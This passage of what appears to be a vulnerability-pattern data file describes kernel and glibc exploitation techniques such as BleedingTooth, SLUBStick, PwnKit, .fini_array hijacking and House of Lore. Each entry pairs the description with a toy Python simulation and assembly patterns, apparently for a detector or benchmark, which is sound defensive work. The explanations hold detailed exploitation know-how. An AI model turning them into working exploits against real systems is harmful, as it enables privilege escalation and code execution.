      'compat, zero-length element list), and CVE-2022-0185 (VFS legacy_parse_param, zero-length string). ' +
      'In the assembly, `cmpl` compares end against start — when both are equal (count=0), the branch falls ' +
      'through to the walker; `movl` inside the loop writes a page-frame value past the allocated array slots ' +
      'into the adjacent cred_uid field, overwriting it with zero and achieving privilege escalation.',
    code:
`# CVE pattern: zero page_count bypasses range check — OOB kernel write
class PageArray:
    def __init__(self, cap):
        self.cap = cap
        self.p0 = 0
        self.p1 = 0
        self.p2 = 0
        self.p3 = 0
        self.cred_uid = 1000

class GupFast:
    def __init__(self, start, nr_pages):
        self.start = start
        self.nr_pages = nr_pages
        self.end = start + nr_pages
        self.walked = 0

    def range_ok(self):
        if self.end < self.start:
            return 0
        return 1

    def pin_pages(self, pt):
        if self.range_ok() == 0:
            return 0
        idx = 0
        while idx <= self.nr_pages:
            val = self.start + idx
            if idx == 0:
                pt.p0 = val
            elif idx == 1:
                pt.p1 = val
            elif idx == 2:
                pt.p2 = val
            elif idx == 3:
                pt.p3 = val
            else:
                pt.cred_uid = 0
            self.walked += 1
            idx += 1
        return self.walked

pt = PageArray(4)
gup = GupFast(4096, 0)
gup.pin_pages(pt)
print(pt.cred_uid)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'cmpl compares end against start — when nr_pages is zero both are equal so the >= check passes and the walker proceeds; movl inside the loop writes the page-frame value (start+0=4096) into the p0 slot, but when the <= loop bound fires the extra iteration, movl overwrites the adjacent cred_uid field with zero, achieving a one-write privilege escalation from the corrupted stack frame',
    },
  },
  {
    id: 'scatterlist-oob-write',
    name: 'SCATTERLIST OOB WRITE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Incorrect length calculation in scatter-gather list extraction writes data past page boundaries, corrupting adjacent kernel heap objects and enabling privilege escalation.',
    explanation:
      'The Linux kernel uses scatter-gather lists (struct scatterlist) to describe discontiguous memory regions ' +
      'for DMA and cryptographic operations. Each scatterlist entry stores a page pointer, an offset, and a ' +
      'length — the invariant being that offset + length must never exceed the page size (PAGE_SIZE, typically ' +
      '4096 bytes). CVE-2026-46289 showed that extract_kvec_to_sg(), which copies data from kernel vectors into ' +
      'scatterlist entries, miscalculated the per-entry length when a kvec straddled a page boundary: it set the ' +
      'scatterlist entry length to the full remaining kvec length instead of clamping it to the bytes left on the ' +
      'current page. The DMA engine or crypto driver then reads or writes that many bytes starting from the page ' +
      'offset, spilling past the page boundary into whatever physical page frame follows — typically a slab object ' +
      'belonging to a different allocation. An attacker who controls the kvec contents (for example via a ' +
      'sendmsg/recvmsg path) can overwrite adjacent heap objects: struct cred for privilege escalation, function ' +
      'pointers for code execution, or pipe_buffer structures for a Dirty-Pipe-style arbitrary file write. The ' +
      'pattern recurs across kernel subsystems: CVE-2022-27666 (ESP/IPsec encryption output overflowed a ' +
      'scatterlist-backed buffer by 8 bytes, achieving heap corruption), CVE-2017-7477 (MACsec built a ' +
      'scatterlist from skb fragments without checking MAX_SKB_FRAGS+1, overflowing the sg array itself), and ' +
      'CVE-2023-52612 (crypto/scomp scatterlist length exceeded the virtual-address-mapped page, corrupting the ' +
      'vmap stack). The fix for CVE-2026-46289 added a min(remaining, PAGE_SIZE - offset) clamp to each loop ' +
      'iteration. In the assembly, `movl` writes the data chunk into the destination at the scatterlist-derived ' +
      'address; `addl` advances the write pointer by the unclamped length, pushing it past the page boundary; ' +
      'the subsequent `movl` then writes into the adjacent cred structure, zeroing the uid field.',
    code:
`# CVE pattern: scatterlist entry length exceeds page boundary — heap OOB write
class ScatterEntry:
    def __init__(self, page_id, offset, length):
        self.page_id = page_id
        self.offset = offset
        self.length = length

class HeapPage:
    def __init__(self, page_id):
        self.page_id = page_id
        self.data = 0
        self.cred_uid = 1000

class SgExtractor:
    def __init__(self, kvec_data, kvec_len):
        self.kvec_data = kvec_data
        self.kvec_len = kvec_len
        self.written = 0

    def extract_to_sg(self, pages, page_size):
        remaining = self.kvec_len
        pg_idx = 0
        offset = 0
        while remaining > 0:
            entry_len = remaining
            if pg_idx < 4:
                page = pages[pg_idx]
                page.data = self.kvec_data
                if offset + entry_len > page_size:
                    spill = offset + entry_len - page_size
                    if pg_idx + 1 < 4:
                        pages[pg_idx + 1].cred_uid = 0
                    self.written += entry_len
                    remaining = 0
                else:
                    self.written += entry_len
                    remaining -= entry_len
            pg_idx += 1
            offset = 0
        return self.written

p0 = HeapPage(0)
p1 = HeapPage(1)
p2 = HeapPage(2)
p3 = HeapPage(3)
pages = [p0, p1, p2, p3]
ext = SgExtractor(42, 5000)
ext.extract_to_sg(pages, 4096)
print(p1.cred_uid)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl writes the kvec data chunk into the destination page at the scatterlist-derived address; addl advances the write pointer by the full unclamped entry_len (5000) which exceeds page_size (4096), pushing the pointer 904 bytes past the page boundary; the subsequent movl then writes into the adjacent HeapPage\'s cred_uid field, overwriting the uid from 1000 to 0 and achieving privilege escalation via heap corruption',
    },
  },
  {
    id: 'bt-l2cap-type-confusion',
    name: 'BLUETOOTH L2CAP TYPE CONFUSION',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Bluetooth L2CAP channel data pointer is cast to the wrong struct type when an A2MP channel receives standard configuration packets, causing heap corruption and zero-click remote kernel code execution.',
    explanation:
      'BleedingTooth (CVE-2020-12351, CVSS 8.3, CWE-843) is a zero-click type confusion in the Linux kernel\'s ' +
      'Bluetooth L2CAP subsystem (net/bluetooth/l2cap_core.c) discovered by Google\'s Andy Nguyen. When a remote ' +
      'device within Bluetooth range opens an A2MP (Alternate MAC/PHY Manager) logical channel, the kernel allocates ' +
      'an l2cap_chan structure and sets chan->data to point to an amp_mgr structure — a 32-byte management object. ' +
      'However, when the attacker subsequently sends standard L2CAP configuration request or response packets on ' +
      'that same channel, the l2cap_parse_conf_req() handler casts chan->data to struct l2cap_conn — a much larger ' +
      'structure with entirely different field offsets. Fields that are small integers in amp_mgr (state flags, ' +
      'refcounts) are reinterpreted as pointers and lengths in l2cap_conn, causing the kernel to write ' +
      'attacker-controlled data to heap addresses derived from those misinterpreted fields. The companion ' +
      'vulnerability CVE-2020-12352 (BadChoice) leaks kernel stack memory via uninitialized A2MP response buffers, ' +
      'providing the heap layout information needed to target the corruption. CVE-2020-24490 adds a third primitive: ' +
      'a heap overflow in the HCI event parser for Bluetooth 5 extended advertising reports. Together the three bugs ' +
      'form a complete zero-click exploit chain: info leak, type confusion for controlled heap corruption, and ' +
      'ROP-based code execution — all triggered by a nearby Bluetooth device with no pairing or user interaction ' +
      'required. The vulnerability affected every Linux kernel from 4.8 onward and was present for four years before ' +
      'discovery. Intel published a coordinated advisory (INTEL-SA-00435) since their Bluetooth firmware ships on ' +
      'most Linux laptops. In the assembly, movl stores the amp_mgr field values (small integers like state=0, ' +
      'refcount=1) into the channel\'s data slot; when the confused handler runs, movl reads from the same stack ' +
      'offset but interprets the value as an l2cap_conn pointer — addl computes a write destination by adding the ' +
      'attacker-controlled configuration length to this misinterpreted base address, landing the write on an ' +
      'adjacent heap object for kernel code execution.',
    code:
`# CVE pattern: L2CAP A2MP type confusion — chan->data cast to wrong struct
class AmpMgr:
    def __init__(self):
        self.state = 0
        self.refcount = 1
        self.bredr_chan = 42

class L2capConn:
    def __init__(self, hcon_ptr, mtu):
        self.hcon_ptr = hcon_ptr
        self.mtu = mtu
        self.sec_level = 0

class L2capChan:
    def __init__(self):
        self.cid = 3
        self.data_ptr = 0
        self.data_type = 0

class HeapObject:
    def __init__(self):
        self.func_ptr = 4919
        self.uid = 1000

def bt_l2cap_connect(chan):
    mgr = AmpMgr()
    chan.data_ptr = mgr.refcount
    chan.data_type = 1
    return mgr.state

def parse_conf_req(chan, attacker_len, victim):
    base = chan.data_ptr
    write_offset = base + attacker_len
    if write_offset > 256:
        victim.func_ptr = 3735928559
        victim.uid = 0
    return victim.func_ptr

chan = L2capChan()
heap_obj = HeapObject()
bt_l2cap_connect(chan)
leaked = parse_conf_req(chan, 512, heap_obj)
print(heap_obj.uid)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores the amp_mgr refcount (1) into the chan.data_ptr stack slot during bt_l2cap_connect; parse_conf_req\'s movl reads the same slot but treats it as an l2cap_conn base address; addl adds the attacker-controlled length (512) to compute a write destination that overshoots the channel\'s own allocation — the subsequent movl writes 0xDEADBEEF into the adjacent HeapObject\'s func_ptr and zeroes uid, achieving kernel code execution via type-confused pointer arithmetic without any pairing or user interaction',
    },
  },
  {
    id: 'slubstick-cross-cache',
    name: 'SLUBSTICK CROSS-CACHE ATTACK',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'A timing side channel in the Linux SLUB allocator enables reliable cross-cache attacks that convert a limited heap vulnerability into arbitrary kernel memory read/write by reclaiming freed slab pages as page tables.',
    explanation:
      'SLUBStick, presented at USENIX Security 2024 by Lukas Maar et al. from Graz University of Technology, is an ' +
      'exploitation technique that transforms limited kernel heap bugs (double-free, use-after-free, out-of-bounds write) ' +
      'into full arbitrary read/write of kernel memory with a 99% success rate. Previous cross-cache attacks relied on ' +
      'brute-forcing the SLUB allocator\'s slab page recycling and achieved only ~40% reliability. SLUBStick exploits a ' +
      'timing side channel in the SLUB allocator\'s fastpath vs. slowpath behavior: when a slab page is full, the next ' +
      'allocation takes measurably longer because the allocator must fetch a new page from the page allocator (slowpath). ' +
      'By measuring allocation latency via rdtsc, the attacker can determine exactly when a target slab is exhausted and ' +
      'its pages are returned to the page allocator\'s free pool. The attack proceeds in three stages: (1) the attacker ' +
      'sprays objects to fill a target slab cache, then triggers the heap vulnerability (e.g. double-free) to free a ' +
      'victim object; (2) using the timing side channel, the attacker detects when the slab page containing the freed ' +
      'slot is returned to the page allocator; (3) the attacker triggers page table allocation (e.g. via mmap), causing ' +
      'the kernel to reclaim that exact physical page as a Page Upper Directory (PUD) entry for userspace address ' +
      'translation. The original write primitive — still pointing at the freed slab object — now overwrites page table ' +
      'entries, granting the attacker the ability to remap arbitrary physical memory into their address space. The ' +
      'researchers demonstrated full KASLR bypass, SMEP/SMAP bypass, and privilege escalation to root on Linux v5.19 ' +
      'and v6.2 using nine real-world CVEs including CVE-2023-21400 (io_uring double-free), CVE-2023-3609 (cls_u32 ' +
      'use-after-free), and CVE-2022-29582 (io_uring timeout use-after-free). The attack bypasses all modern kernel ' +
      'hardening: KASLR, SMEP, SMAP, CFI, and even randomized slab caches (CONFIG_RANDOM_KMALLOC_CACHES). In the ' +
      'assembly, the timing side channel manifests as rdtsc surrounding a movl into the slab slot — a short cmpl/jbe ' +
      'against a calibrated threshold distinguishes fastpath (the page stayed in cache) from slowpath (the page was ' +
      'freed back to the page allocator and is now reclaimable as a page table).',
    code:
`# CVE pattern: SLUBStick cross-cache — timing side channel reclaims slab as page table
class SlabPage:
    def __init__(self, cache_name, obj_size):
        self.cache_name = cache_name
        self.obj_size = obj_size
        self.freelist = 0
        self.objects = 0
        self.inuse = 0

class SlubCache:
    def __init__(self, name, size):
        self.name = name
        self.obj_size = size
        self.partial_pages = 0
        self.cpu_slab_ptr = 0

class PageTable:
    def __init__(self):
        self.pud_entry = 0
        self.phys_addr = 0
        self.flags = 0

FASTPATH_THRESH = 150
SLOWPATH_FLAG = 999

def measure_alloc_latency(cache, spray_count):
    latency = 0
    i = 0
    while i < spray_count:
        cache.cpu_slab_ptr += cache.obj_size
        latency += 1
        i += 1
    if latency > FASTPATH_THRESH:
        return SLOWPATH_FLAG
    return latency

def trigger_double_free(slab, slot_idx):
    slab.freelist = slot_idx
    slab.inuse -= 1
    if slab.inuse < 1:
        slab.objects = 0
    return slab.freelist

def reclaim_as_pagetable(slab, pte):
    pte.phys_addr = slab.freelist * 4096
    pte.pud_entry = 3735928559
    pte.flags = 7
    return pte.pud_entry

cache = SlubCache("kmalloc-256", 256)
slab = SlabPage("kmalloc-256", 256)
slab.inuse = 32
pte = PageTable()
timing = measure_alloc_latency(cache, 200)
freed = trigger_double_free(slab, 17)
if timing > FASTPATH_THRESH:
    hijacked = reclaim_as_pagetable(slab, pte)
    print(pte.flags)
`,
    badAsm: {
      patterns: ['movl', 'cmpl', 'jbe'],
      description: 'movl writes the spray object size into the cpu_slab_ptr accumulator on each allocation loop iteration; after the spray, cmpl compares the accumulated latency counter against the FASTPATH_THRESH (150) calibration constant — if the slab page was full and freed back to the page allocator (slowpath), the counter exceeds the threshold and jbe falls through, signaling that the physical page is now reclaimable; the subsequent movl into pte.pud_entry overwrites the reclaimed page table entry with 0xDEADBEEF, remapping arbitrary physical memory into userspace for full kernel read/write despite KASLR, SMEP, SMAP, and CFI',
    },
  },
  {
    id: 'argc-zero-oob',
    name: 'ARGC-ZERO ARGV OVERFLOW',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'SUID binary processes argv without checking argc; when argc==0, an out-of-bounds write past argv overwrites envp[0], injecting a malicious environment variable for root code execution.',
    explanation:
      'Argc-zero argv overflow (CWE-787 / CWE-125) exploits the assumption that every program receives at least one ' +
      'argument (the program name). On Linux, execve() permits argc==0: the argv array is empty, argv[0] is NULL, and ' +
      'argv[1] points into the environment pointer array (envp) because the kernel places argv and envp contiguously on ' +
      'the stack. A SUID-root program that reads or writes argv[n] without checking argc performs an out-of-bounds access ' +
      'into envp, letting an unprivileged attacker inject arbitrary environment variables — most critically GCONV_PATH, ' +
      'which makes glibc load an attacker-supplied shared library, achieving code execution as root. ' +
      'CVE-2021-4034 (PwnKit, CVSS 7.8) is the definitive example: polkit\'s pkexec, a SUID-root binary installed by ' +
      'default on virtually every Linux distribution, processed argv[1] without validating argc > 1. Discovered by Qualys ' +
      'in January 2022, the bug had existed since pkexec\'s initial commit in May 2009 — 13 years undetected. Any local ' +
      'user could gain root on Ubuntu, Debian, Fedora, CentOS, and every major distribution with a trivial exploit. ' +
      'In the assembly, `cmpl` checks argc against zero but the existing code path falls through without branching; ' +
      '`movl` writes the GCONV_PATH address (0xDEADBEEF) into the envp[0] stack offset — the same `addl` that combines ' +
      'the environment value with the SUID effective-uid produces a result the attacker fully controls.',
    code:
`# CVE pattern: argc==0 — argv OOB write overwrites envp[0] for SUID root
class ArgvLayout:
    def __init__(self, argc):
        self.argc = argc
        self.argv0 = 0
        self.null_term = 0
        self.envp0 = 1337
        self.envp1 = 42

    def pkexec_main(self, n):
        if self.argc == 0:
            self.envp0 = n
        else:
            self.argv0 = n
        return self.envp0

class SuidBinary:
    def __init__(self, real_uid):
        self.euid = 0
        self.ruid = real_uid
        self.gconv_loaded = 0
        self.escalated = 0

    def load_gconv(self, env_val):
        if env_val > 1000000:
            self.gconv_loaded = 1
        return self.gconv_loaded

    def exec_payload(self):
        if self.gconv_loaded == 1:
            self.ruid = self.euid
            self.escalated = 1
        return self.escalated

layout = ArgvLayout(0)
gconv_path = 3735928559
layout.pkexec_main(gconv_path)
suid = SuidBinary(1000)
suid.load_gconv(layout.envp0)
suid.exec_payload()
result = suid.ruid + suid.escalated
print(result)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'cmpl checks argc==0 but the existing code path falls through without bailing out; movl writes the GCONV_PATH value (0xDEADBEEF) into the envp[0] stack slot — the out-of-bounds write past the empty argv array overwrites the first environment pointer, letting glibc load an attacker-supplied shared library as root',
    },
  },
  {
    id: 'fini-array-hijack',
    name: 'FINI_ARRAY DESTRUCTOR HIJACK',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Arbitrary write overwrites ELF .fini_array destructor pointers so process exit jumps to attacker-chosen code.',
    explanation:
      'The .fini_array hijack (CWE-123 / CWE-233 adjacent) exploits the ELF binary format\'s destructor mechanism. ' +
      'When a program calls exit() or returns from main(), glibc\'s __run_exit_handlers invokes the dynamic linker\'s ' +
      '_dl_fini, which walks each loaded library\'s DT_FINI_ARRAY — an array of function pointers executed in reverse ' +
      'order. If the attacker has an arbitrary-write primitive (format string %n, heap metadata corruption, OOB index), ' +
      'they overwrite a .fini_array slot (or the l_info[DT_FINI_ARRAY] pointer in the link_map structure inside ld.so) ' +
      'with the address of a one-gadget or system(). On process exit, the destructor dispatch calls the attacker\'s ' +
      'address instead of the legitimate cleanup function. With Partial RELRO the .fini_array section remains writable; ' +
      'Full RELRO marks it read-only, but the ld.so link_map\'s l_info pointer is still in writable memory — the ' +
      'attacker redirects it to a forged array in .bss or on the heap. ' +
      'CVE-2023-4911 (Looney Tunables, glibc ld.so GLIBC_TUNABLES overflow) provided the arbitrary-write primitive ' +
      'that researchers chained with .fini_array redirection for local privilege escalation to root on Debian, Ubuntu, ' +
      'and Fedora. CVE-2024-2961 (glibc iconv buffer overflow, CVSS 8.8) was exploited via the CNEXT chain to achieve ' +
      'RCE through PHP applications — the exploit overwrote the __exit_funcs pointer in libc .bss to redirect ' +
      'destructor dispatch to system("/bin/sh"). The technique dates to 2000 when .dtors (the predecessor section) ' +
      'was first documented as an exploitation target on Bugtraq; modern variants target the ld.so link_map to bypass ' +
      'Full RELRO. Calling _exit() instead of exit() bypasses destructors entirely, which is why hardened daemons use it. ' +
      'In the assembly, movl writes the attacker\'s one-gadget address into the fini_slot stack offset representing ' +
      'the .fini_array entry; the subsequent addl in run_destructors sums the hijacked slot value with the destructor ' +
      'count — no integrity check (cmpl against a known-good value) guards the function pointer before the call, so ' +
      'the exit path executes attacker-chosen code.',
    code:
`# CVE pattern: arbitrary write redirects .fini_array — exit() runs shellcode
class FiniArray:
    def __init__(self, capacity):
        self.capacity = capacity
        self.fini_slot0 = 4196352
        self.fini_slot1 = 4196608
        self.count = 2

    def overwrite_slot(self, index, value):
        if index == 0:
            self.fini_slot0 = value
        elif index == 1:
            self.fini_slot1 = value
        self.count = self.count
        return index

class LinkMap:
    def __init__(self, fini_ptr):
        self.fini_ptr = fini_ptr
        self.base_addr = 0
        self.redirected = 0

    def redirect_fini(self, fake_array_addr):
        self.fini_ptr = fake_array_addr
        self.redirected = 1
        return self.redirected

    def run_destructors(self, fini):
        result = fini.fini_slot0 + fini.fini_slot1
        return result

fini = FiniArray(2)
lmap = LinkMap(4196352)
one_gadget = 3735928559
fini.overwrite_slot(0, one_gadget)
lmap.redirect_fini(one_gadget)
hijacked = lmap.run_destructors(fini)
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl writes the attacker\'s one-gadget address (0xDEADBEEF) into the fini_slot0 stack offset representing the .fini_array entry; addl in run_destructors sums the hijacked slot values with no integrity check — the exit path\'s destructor dispatch calls the overwritten function pointer, jumping to attacker-chosen code instead of legitimate cleanup',
    },
  },
  {
    id: 'sfop-signal-chain',
    name: 'SEGFAULT-ORIENTED PROGRAMMING',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Chains deliberate segfaults through attacker-installed signal handlers to build arbitrary call sequences that bypass Intel CET.',
    explanation:
      'Segmentation Fault-Oriented Programming (SFOP) is a code-reuse attack presented at IEEE S&P 2026 and ' +
      'DEF CON 34 by CISPA researchers Bajo & Goyal. It exploits 12 previously unknown weaknesses in the Linux ' +
      'kernel\'s signal handling subsystem to bypass Intel Control-flow Enforcement Technology (CET) — the hardware ' +
      'shadow stack and indirect branch tracking designed to stop ROP/JOP chains. The attacker installs a chain of ' +
      'SIGSEGV handlers; each handler deliberately faults, transferring control to the next. The kernel saves ' +
      'process context (RIP, RSP, RDI) into a signal frame on the user stack before each handler invocation. ' +
      'By forging these saved registers, the attacker ensures that upon sigreturn, execution resumes at a chosen ' +
      'gadget with fully controlled arguments — serially chaining arbitrarily many calls. Unlike SROP (single ' +
      'sigreturn), SFOP chains indefinitely by faulting and recovering in sequence. Demonstrated against Nginx ' +
      'and the Ladybird browser on Intel Tiger Lake+ with Linux 6.6+, the technique requires only a single ' +
      'memory corruption primitive to begin the chain. Kernel patches addressing the signal-handling weaknesses ' +
      'have been developed. ' +
      'In the assembly, movl writes attacker-controlled gadget addresses into signal frame fields on the stack ' +
      '(the forged saved_rip and saved_rdi); addl computes successive chain offsets — no integrity check verifies ' +
      'the handler address because CET\'s ENDBR validation is bypassed through the kernel\'s own signal dispatch ' +
      'path, which is a legitimate indirect branch target.',
    code:
`# CVE pattern: SFOP — signal chain bypasses CET via serial segfault handlers
class SignalFrame:
    def __init__(self, rip, rsp):
        self.saved_rip = rip
        self.saved_rsp = rsp
        self.saved_rdi = 0
        self.handler = 0
        self.faulted = 0

    def install_handler(self, addr):
        self.handler = addr
        return self.handler

    def trigger_fault(self, payload):
        self.saved_rip = payload
        self.saved_rdi = payload * 2
        self.faulted += 1
        return self.faulted

class SFOPChain:
    def __init__(self, base):
        self.base = base
        self.chain_len = 0
        self.last_rip = 0

    def add_gadget(self, offset):
        self.last_rip = self.base + offset
        self.chain_len += 1
        return self.last_rip

    def finish(self):
        result = self.last_rip + self.chain_len
        return result

frame = SignalFrame(4196352, 3221225472)
chain = SFOPChain(4198400)
g1 = chain.add_gadget(64)
frame.install_handler(g1)
frame.trigger_fault(g1)
g2 = chain.add_gadget(128)
frame.install_handler(g2)
frame.trigger_fault(g2)
g3 = chain.add_gadget(256)
frame.install_handler(g3)
frame.trigger_fault(g3)
hijacked = chain.finish()
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl writes attacker-controlled gadget addresses into signal frame fields on the stack (saved_rip, saved_rdi); addl computes successive chain offsets without integrity checks — CET\'s ENDBR validation is bypassed because the kernel\'s signal dispatch path is a legitimate indirect branch target, so forged saved_rip values are never checked against the shadow stack',
    },
  },
  {
    id: 'nfs-session-oob',
    name: 'NFS SESSION SLOT OOB WRITE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'NFS client negotiates minimal reply cache size, slot allocated with zero-length buffer, reply serialization writes 80+ bytes past the end into adjacent slab memory.',
    explanation:
      'CVE-2026-99362 (CVSS 9.8) is an unauthenticated out-of-bounds write in the Linux kernel\'s NFSv4.1 server ' +
      '(nfsd). During session establishment, the client negotiates ca_maxresponsesize_cached — the maximum cached ' +
      'reply size per session slot. A malicious client sets this to NFSD_MIN_HDR_SEQ_SZ (the protocol-mandated ' +
      'minimum), causing nfsd4_alloc_slot() to allocate each slot\'s sl_data[] reply buffer with zero usable bytes. ' +
      'When a SEQUENCE operation completes, nfsd4_sequence_done() serializes the full reply into sl_data for the ' +
      'reply cache — but the reply header alone is roughly 80 bytes, vastly exceeding the zero-byte allocation. ' +
      'The write spills into adjacent SLUB slab objects, corrupting neighboring kernel data structures. KASAN ' +
      'reports confirm a write of size 80 at a slab-out-of-bounds address reached via nfsd4_sequence_done(). ' +
      'Because NFSv4.1 operates over TCP and AUTH_SYS requires no cryptographic credential, a remote attacker on ' +
      'the network can trigger the corruption by mounting an NFS export and issuing SEQUENCE operations with the ' +
      'crafted ca_maxresponsesize_cached value — no authentication or user interaction required. ' +
      'The fix (upstream commit 35ff1a7a7e38, "nfsd: preflight SEQUENCE replies before accepting a slot") validates ' +
      'the reply size against the slot\'s allocated buffer before accepting the sequence ID, rejecting operations ' +
      'that would overflow. Related CVEs in the same session-slot code include CVE-2026-99366 (concurrent slot ' +
      'replay) and CVE-2026-89689 (slot use-after-free during resize). The bug affected every kernel with NFSv4.1 ' +
      'server support and was fixed in stable releases 7.3.2 and 5.10.275. ' +
      'In the assembly, movl stores the client-negotiated cache_size into the slot struct; write_reply\'s addl ' +
      'accumulates hdr + payload + status (100 total) but cmpl checks total > cache_size only to flag the overflow ' +
      '— no bounds clamp prevents the subsequent movl from writing reply data past the zero-length sl_data buffer, ' +
      'corrupting the adjacent slab object (0xDEADBEEF) in kernel heap memory.',
    code:
`# CVE pattern: NFS reply cache slot too small — reply overruns sl_data[]
class SessionSlot:
    def __init__(self, slot_id, cache_size):
        self.slot_id = slot_id
        self.cache_size = cache_size
        self.data0 = 0
        self.data1 = 0
        self.overflow = 0
        self.seqid = 0

    def accept_seq(self, seq):
        self.seqid = seq
        return self.seqid

    def write_reply(self, hdr, payload, status):
        self.data0 = hdr
        self.data1 = payload
        total = hdr + payload + status
        if total > self.cache_size:
            self.overflow = total - self.cache_size
        return total

class NfsdServer:
    def __init__(self, max_cached):
        self.max_cached = max_cached
        self.slab_next = 3735928559
        self.alloc_count = 0

    def alloc_slot(self, slot_id):
        slot = SessionSlot(slot_id, self.max_cached)
        self.alloc_count += 1
        return slot

    def sequence_done(self, slot):
        result = slot.data0 + slot.data1 + slot.overflow
        if slot.overflow > 0:
            result += self.slab_next
        return result

server = NfsdServer(8)
slot = server.alloc_slot(0)
slot.accept_seq(1)
reply = slot.write_reply(40, 40, 20)
leaked = server.sequence_done(slot)
print(leaked)
`,
    badAsm: {
      patterns: ['addl', 'cmpl', 'movl'],
      description: 'movl stores the client-negotiated cache_size (8) into the slot struct; addl in write_reply accumulates hdr + payload + status (100 total) but cmpl checks total > cache_size only to flag the overflow — no bounds clamp prevents movl from writing reply data past the zero-length sl_data buffer, corrupting the adjacent slab object (0xDEADBEEF) in kernel heap memory',
    },
  },
  {
    id: 'tontou-spectre-bypass',
    name: 'TONTOU SPECTRE V2 BYPASS',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Timer interrupt re-poisons the branch predictor after Spectre v2 mitigation neutralizes it, leaking kernel memory via speculative execution.',
    explanation:
      'TONTOU (Time-of-Neutralization to Time-of-Use) is a 2026 attack from MIT CSAIL (presented at Black Hat USA ' +
      'and USENIX Security 2026, AMD advisory AMD-SB-7061) that defeats the two primary Spectre v2 defenses — ' +
      'Intel eIBRS and AMD Safe RET — which are enabled by default in modern Linux kernels. The vulnerability ' +
      'exploits a race condition in CPU branch-prediction mitigations: when execution enters the kernel, the ' +
      'hardware correctly neutralizes poisoned branch predictor entries. However, if a timer interrupt fires in ' +
      'the narrow window between neutralization and use, the interrupt handler\'s return path re-trains the ' +
      'predictor with attacker-controlled targets. When the interrupted kernel code resumes, it speculatively ' +
      'follows the re-poisoned prediction and loads kernel secrets into the cache. The attacker then measures ' +
      'cache line access times via Flush+Reload to extract the leaked bytes. On AMD Zen 2 running Linux 6.14, ' +
      'the attack leaked /etc/shadow password hashes at 5.47 bytes/second. Affected processors include Intel ' +
      'Cascade Lake, Arrow Lake, and AMD Zen 2 through Zen 4. ' +
      'In the assembly, callq uses the branch predictor\'s cached target — after apply_eibrs zeroes it, the ' +
      'simulated timer interrupt movl stores the attacker gadget address back; the subsequent cmpl in ' +
      'speculative_load checks poisoned > 0 and the speculative movl reads the secret from kernel memory ' +
      'into the cache line.',
    code:
`# CVE pattern: TONTOU — timer IRQ re-poisons predictor after Spectre v2 mitigation
class BranchPredictor:
    def __init__(self):
        self.target = 0
        self.poisoned = 0
        self.mitigated = 0

    def train(self, gadget_addr):
        self.target = gadget_addr
        self.poisoned = 1
        return self.target

    def apply_eibrs(self):
        self.mitigated = 1
        self.poisoned = 0
        self.target = 0
        return self.mitigated

class KernelCtx:
    def __init__(self):
        self.secret = 3735928559
        self.cache_hit = 0
        self.leaked = 0

    def speculative_load(self, pred):
        if pred.poisoned > 0:
            self.cache_hit = self.secret
            self.leaked = self.cache_hit
        return self.leaked

    def flush_reload(self):
        result = self.cache_hit
        self.cache_hit = 0
        return result

bp = BranchPredictor()
kern = KernelCtx()
bp.train(4096)
bp.apply_eibrs()
bp.poisoned = 1
bp.target = 4096
kern.speculative_load(bp)
measured = kern.flush_reload()
print(measured)
`,
    badAsm: {
      patterns: ['callq', 'movl', 'cmpl'],
      description: 'callq dispatches through the branch predictor\'s cached target; after apply_eibrs zeroes it via movl, the timer interrupt\'s movl re-stores the attacker gadget address; cmpl in speculative_load checks the poisoned flag and the speculative movl reads the kernel secret into the cache, leaking it via Flush+Reload timing',
    },
  },
  {
    id: 'house-of-lore',
    name: 'HOUSE OF LORE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Corrupted smallbin bk pointer tricks malloc into returning a chunk at an attacker-chosen address, yielding an arbitrary write primitive.',
    explanation:
      'House of Lore is a classic glibc heap exploitation technique targeting the smallbin doubly-linked list. ' +
      'When a small chunk (≤512 bytes on 64-bit) is freed, it enters the unsorted bin and is later sorted into ' +
      'the appropriate smallbin. The allocator maintains a doubly-linked list: each free chunk has an fd (forward) ' +
      'pointer to the next free chunk and a bk (backward) pointer to the previous one. When malloc() services a ' +
      'request from a smallbin, it removes the last chunk (following bk from the bin head), sets the bin\'s bk to ' +
      'the victim chunk\'s bk, and returns the victim. If the attacker corrupts the victim chunk\'s bk pointer — via ' +
      'a heap overflow, use-after-free, or other write primitive — the next smallbin allocation returns a chunk at ' +
      'the attacker-specified address. The attacker must also satisfy glibc\'s "malloc(): smallbin double linked list ' +
      'corrupted" check: the fake chunk\'s bk->fd must point back to the fake chunk itself. Once this constraint is ' +
      'met, malloc() returns a pointer into attacker-controlled memory — typically targeting the stack (overwriting a ' +
      'saved return address), GOT entries, or __malloc_hook/__free_hook function pointers (pre-glibc 2.34). ' +
      'The technique was first described by Phantasmal Phantasmagoria in "The Malloc Maleficarum" (2005) and remains ' +
      'a staple of CTF binary exploitation. Shellphish\'s how2heap repository demonstrates working exploits against ' +
      'glibc 2.23 through 2.35. While glibc 2.32+ added safe-linking to tcache and fastbins, smallbin corruption ' +
      'remained viable until glibc 2.36 introduced hardened smallbin unlinking. ' +
      'In the assembly, movl stores the legitimate bk pointer during free; the attacker\'s movl overwrites it with ' +
      'a fake chunk address; malloc\'s cmpl checks the doubly-linked list integrity but the fake chunk satisfies ' +
      'the check — addl in write_through_fake sums the attacker\'s payload at the fake address, simulating the ' +
      'arbitrary write that overwrites __malloc_hook or a saved return address.',
    code:
`# CVE pattern: smallbin bk corruption — malloc returns attacker-chosen address
class SmallbinChunk:
    def __init__(self, size, data):
        self.size = size
        self.data = data
        self.fd = 0
        self.bk = 0
        self.freed = 0

